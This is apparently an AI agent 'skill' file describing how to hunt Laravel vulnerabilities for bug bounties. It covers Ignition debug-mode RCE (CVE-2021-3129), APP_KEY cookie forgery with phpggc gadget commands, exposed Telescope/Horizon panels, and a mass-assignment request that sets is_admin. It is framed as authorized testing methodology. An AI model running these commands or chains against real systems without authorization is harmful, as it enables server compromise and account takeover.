---
name: hunt-laravel
description: 'Hunts Laravel (PHP) application vulnerabilities and RCE — APP_DEBUG=true
  Ignition debug-mode RCE (CVE-2021-3129, the Laravel debug page / Whoops + Ignition
  solution chain), .env / APP_KEY leakage and the cookie-decryption→deserialization RCE
  chain (forged/decrypted laravel_session and XSRF-TOKEN once APP_KEY is known),
  exposed debug and monitoring panels (Laravel Telescope /telescope, Horizon /horizon,
  log-viewer, Debugbar, /_ignition/health-check), debug-page data leakage (stack traces,
  env dump, queries), Eloquent mass-assignment privilege escalation, and signed-URL /
  HMAC bypass. Use when the target is Laravel (laravel_session cookie, XSRF-TOKEN,
  X-Powered-By PHP, Ignition/Whoops error page, /telescope), confirming debug mode,
  leaking APP_KEY/.env, forging or decrypting cookies, or escalating to RCE. Activates
  for laravel_session cookies, /_ignition/execute-solution, /.env probes, /telescope and
  /horizon, and APP_KEY decryption.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- laravel
- php
- APP_DEBUG
- ignition-RCE
- CVE-2021-3129
- APP_KEY
- cookie-deserialization
- telescope
- horizon
- mass-assignment
- bug-bounty
- ATT&CK-T1190
- OWASP-A05
- OWASP-A06
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
owasp:
- A05:2021-Security-Misconfiguration
- A06:2021-Vulnerable-and-Outdated-Components
related_skills:
- hunt-rce
- hunt-deserialization
- source-leak-hunt
- hunt-jwt
---
# Hunt: Laravel Misconfiguration & RCE

## When to Use

Use this skill when the target is a Laravel / PHP application — identified by a `laravel_session`
cookie, an `XSRF-TOKEN` cookie, an Ignition/Whoops error page, or `/telescope`/`/horizon`
panels. The two crown jewels are **`APP_DEBUG=true` Ignition RCE (CVE-2021-3129)** — the verbose
debug page exposes a `/_ignition/execute-solution` endpoint that, on a vulnerable Facade
Ignition, escalates to remote code execution via log-file poisoning — and **`APP_KEY` leakage**,
which lets an attacker decrypt and forge Laravel's encrypted cookies, opening a
cookie→deserialization RCE / session-forgery path.

Value is highest where debug mode is on in production, where `.env`/`APP_KEY` leaks, or where
Telescope/Horizon/log-viewer panels are exposed unauthenticated. Priority targets:

- Production Laravel with `APP_DEBUG=true` (Ignition error page, env dump in stack traces)
- Exposed `.env` (see hunt-springboot/web-enumeration patterns) leaking `APP_KEY`
- Unauthenticated `/telescope`, `/horizon`, log-viewer, Debugbar
- Older Facade Ignition (`< 2.5.2`) reachable via `/_ignition/execute-solution`

**Authorization:** only test in-scope Laravel targets under a written engagement. Ignition RCE,
cookie-deserialization RCE, and mass-assignment escalation execute code or alter accounts — confirm
RCE is in scope, prefer a benign proof (write a unique marker / OOB callback / `id`), don't run
destructive commands, and treat a leaked `APP_KEY` as a live secret: prove the decrypt/forge on
your own test session, not a real user's.

## Prerequisites

- `curl` for endpoint probing and the Ignition exploit request flow.
- `php` + Laravel's encryption primitives (or a known PoC like the Ambionics CVE-2021-3129 chain /
  `laravel-crypto-killer` style tooling) to decrypt/forge cookies once `APP_KEY` is known.
- `phpggc` for PHP deserialization gadget chains (the cookie/`X-XSRF-TOKEN` sink).
- The Laravel + Facade Ignition versions if discoverable (composer.lock leak, error page footer).

## The RCE/Decrypt Proof Gate (read first — non-negotiable)

**A debug page is not a finding. The claim requires confirmed code execution, or a decrypted/
forged cookie that authenticates — not merely a visible stack trace.**

**NOT confirmation:**
- The Ignition/Whoops error page renders — that's an information leak (report as such), not RCE.
- `/_ignition/health-check` returns 200 — Ignition is present, but the exploit hasn't run.
- You have `APP_KEY` but never decrypted/forged a cookie the server accepts.

**IS confirmation:**
- A benign command runs via the Ignition log-poison chain (a unique file written / `id` output /
  OOB callback).
- With the leaked `APP_KEY`, you **decrypt** a captured `laravel_session` (recovering its
  plaintext) and/or **forge** one the server accepts as an authenticated session.
- A `phpggc` gadget delivered through the encrypted-cookie sink yields an OOB/command callback.

**Workflow:** confirm `APP_DEBUG`/Ignition exposure → run the RCE chain to a benign proof, **or**
obtain `APP_KEY` and demonstrate a decrypt/forge that the app honors → only then claim. A stack
trace alone is an info-leak finding, not RCE.

## Workflow

### Step 1 — Fingerprint Laravel
```bash
curl -sI https://target.com | grep -i 'set-cookie' | grep -iE 'laravel_session|XSRF-TOKEN'
curl -s https://target.com/nonexistent-xyz | grep -iE 'Whoops|Ignition|Illuminate\\\\'   # error page leaks framework
```

### Step 2 — Confirm debug mode
Trigger an error (bad route, malformed param) and look for a full Ignition/Whoops page: stack
trace, environment variables, DB queries, and request data. That verbose page == `APP_DEBUG=true`.

### Step 3 — Ignition RCE (CVE-2021-3129)
On vulnerable Facade Ignition, the `executeSolution` endpoint + `MakeViewVariableOptionalSolution`
lets you poison a log file with PHP then include it. Probe the endpoint, then run a known PoC:
```bash
curl -s -o /dev/null -w "%{http_code}\n" https://target.com/_ignition/health-check   # Ignition present?
# Exploitation (log-poison → include). Use a maintained PoC, e.g. the Ambionics chain:
#   python3 laravel-ignition-rce.py https://target.com 'id'    (or via phpggc Monolog/Laravel RCE gadget)
# Confirm with a benign command (write a unique marker / OOB callback), not a destructive one.
```
The endpoint shape is a `POST /_ignition/execute-solution` with a JSON body naming the solution
class and `parameters` (the `viewFile`/`variableName` log path and contents) — drive it via the PoC.

### Step 4 — APP_KEY leak → cookie decryption / forgery
If `.env` leaks (or `APP_KEY` surfaces in a debug dump / `configprops`-style leak), Laravel's
`Crypt`/cookie encryption is broken open. Capture a `laravel_session`/`XSRF-TOKEN` cookie and:
```bash
# Decrypt a captured cookie with the known APP_KEY (AES-256-CBC + HMAC, base64 JSON envelope)
#   → recover plaintext session id / CSRF token
# Forge a cookie the app will accept (valid MAC), or deliver a serialized PHP object
#   through the encrypted-cookie deserialization sink:
phpggc Laravel/RCE9 system 'id' -b      # craft a base64 gadget, then encrypt with APP_KEY and set as the cookie
```
This is the classic `APP_KEY` → cookie-deserialization RCE chain; confirm with a benign payload.

### Step 5 — Exposed debug / monitoring panels
```bash
for p in telescope horizon log-viewer _debugbar/open _ignition/health-check; do
  curl -s -o /dev/null -w "%{http_code}  /$p\n" "https://target.com/$p"; done
```
`/telescope` and `/horizon` leak requests, queries, jobs, cache keys, and frequently credentials/
tokens in captured payloads; Debugbar exposes the same per-request. Unauthenticated access = a
data-leak finding and a feeder for the chains above.

### Step 6 — Mass assignment (Eloquent)
Where a model lacks a strict `$fillable`/uses `$guarded = []`, send extra fields the form never
includes to escalate:
```bash
curl -s -X POST https://target.com/profile -H 'Content-Type: application/json' \
  -b "laravel_session=..." -d '{"name":"x","is_admin":true,"role":"admin"}'
```
Confirm the privileged field actually persisted (re-read the profile), per the Gate.

### Step 7 — Signed-URL / HMAC bypass
Laravel signed URLs (`URL::signedRoute`) append a `signature`. Test tampering the payload while
keeping/cropping the signature, expired-but-accepted links, and any endpoint that trusts the URL
without `hasValidSignature`.

## Payload / Endpoint Reference

```
# Debug mode            verbose Whoops/Ignition page (stack trace + env + queries) = APP_DEBUG=true
# Ignition RCE          POST /_ignition/execute-solution (MakeViewVariableOptionalSolution log-poison) — CVE-2021-3129
# APP_KEY chain          .env/APP_KEY leak → decrypt/forge laravel_session/XSRF-TOKEN → phpggc Laravel/RCE* deserialization
# Panels                 /telescope  /horizon  /log-viewer  /_debugbar/open  /_ignition/health-check
# Mass assignment        extra JSON fields (is_admin/role) when $guarded=[] / no $fillable
# Signed URL             tamper payload vs signature; expired-link acceptance; missing hasValidSignature
```

## Validation Gate (before reporting)

Confirm all three — the grounding gate:

1. **What can the attacker do now?** Confirmed RCE (benign marker/`id`/OOB callback via Ignition or
   the cookie chain), a decrypted/forged cookie the server authenticates, or a persisted
   privilege escalation. A visible stack trace is an info-leak finding, not RCE.
2. **What does the victim lose?** Full server compromise (RCE), session/account integrity
   (cookie forgery → ATO), or admin access (mass assignment). Name the concrete loss.
3. **Reproducible in 10 minutes from scratch?** The exact request/PoC, the benign proof it
   produces, and a re-run — no reliance on a since-rotated `APP_KEY` or a one-time debug state.

## Key Concepts

| Term | Definition |
|------|-----------|
| **APP_DEBUG** | When true, Laravel serves verbose Ignition/Whoops pages leaking env, queries, and traces |
| **Ignition RCE** | CVE-2021-3129 — `execute-solution` log-poison → file include → code execution on vulnerable Facade Ignition |
| **APP_KEY** | Laravel's encryption key; leaked, it lets an attacker decrypt/forge encrypted cookies |
| **Cookie deserialization** | A `phpggc` gadget encrypted with the leaked `APP_KEY` and set as a cookie → RCE on unserialize |
| **Telescope / Horizon** | Laravel debug/queue dashboards; exposed, they leak requests, queries, jobs, and secrets |
| **Mass assignment** | Eloquent binding of unlisted attributes (`$guarded=[]`) → privilege escalation via extra fields |

## Tools & Systems

- **curl** — fingerprinting, debug confirmation, Ignition/panel probing, mass-assignment tests
- **phpggc** — PHP deserialization gadget chains for the encrypted-cookie / Ignition sinks
- **CVE-2021-3129 PoC (e.g. Ambionics chain)** — the Ignition log-poison exploitation
- **Laravel Crypt tooling** — decrypt/forge cookies once `APP_KEY` is known

## Common Pitfalls

- **Reporting the debug page as RCE.** A verbose stack trace is information disclosure — escalate
  to a confirmed command or decrypt/forge to claim RCE (see the Proof Gate).
- **Holding APP_KEY without using it.** The finding is the demonstrated decrypt/forge, not
  possession of the key.
- **Assuming all Ignition is vulnerable.** CVE-2021-3129 needs a vulnerable Facade Ignition
  version *and* a writable, includable log path — verify, don't assume.
- **Destructive RCE on prod.** Use benign proofs; never run data-altering commands.
- **Missing the panels.** `/telescope`/`/horizon` are easy wins and feed the `APP_KEY`/session
  chains — always enumerate them.

## Related Skills & Chains

- **hunt-rce** — Ignition and the cookie chain are RCE primitives; this skill is the Laravel-
  specific delivery, hunt-rce the exploitation discipline.
- **hunt-deserialization** — the leaked-`APP_KEY` cookie sink is a PHP object-injection target;
  pair the decrypt/forge here with `phpggc` gadget construction there.
- **source-leak-hunt** — `.env`/`APP_KEY`/`composer.lock` exposure is the upstream leak that
  unlocks the cookie chain; validate and mine it there.
- **hunt-jwt** — where Laravel issues JWTs (e.g. `tymon/jwt-auth`), a leaked signing secret feeds
  token forgery via the JWT skill.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. The upstream source was returned only in summarized
form at authoring time; this skill was written from established, accurate Laravel assessment
methodology (APP_DEBUG/Ignition RCE CVE-2021-3129, APP_KEY cookie-deserialization, Telescope/
Horizon exposure, Eloquent mass assignment, signed-URL bypass).*
